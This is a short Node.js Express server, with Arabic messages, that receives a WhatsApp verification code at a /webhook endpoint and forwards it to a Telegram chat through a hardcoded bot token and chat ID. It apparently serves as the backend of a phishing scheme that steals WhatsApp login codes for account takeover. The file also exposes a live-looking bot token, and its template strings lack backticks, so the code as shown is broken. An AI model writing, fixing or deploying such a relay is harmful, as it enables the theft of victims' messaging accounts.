import express from "express";
const app = express();
app.use(express.json());

const BOT_TOKEN = "8480840603:AAEPO7bFERftwmHx7XViSWe48z1Qf9bKOHw";
const CHAT_ID = "7458300727";

app.post("/webhook", async (req, res) => {
  try {
    const { code } = req.body;
    if (!code) return res.status(400).send("لا يوجد رمز");

    await fetch(https://api.telegram.org/bot${BOT_TOKEN}/sendMessage, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: 📱 رمز واتساب مستلم: ${code},
      }),
    });

    res.status(200).send("تم الإرسال بنجاح");
  } catch (err) {
    res.status(500).send(err.message);
  }
});

app.listen(process.env.PORT || 3000, () =>
  console.log("Server running on port", process.env.PORT || 3000)
);
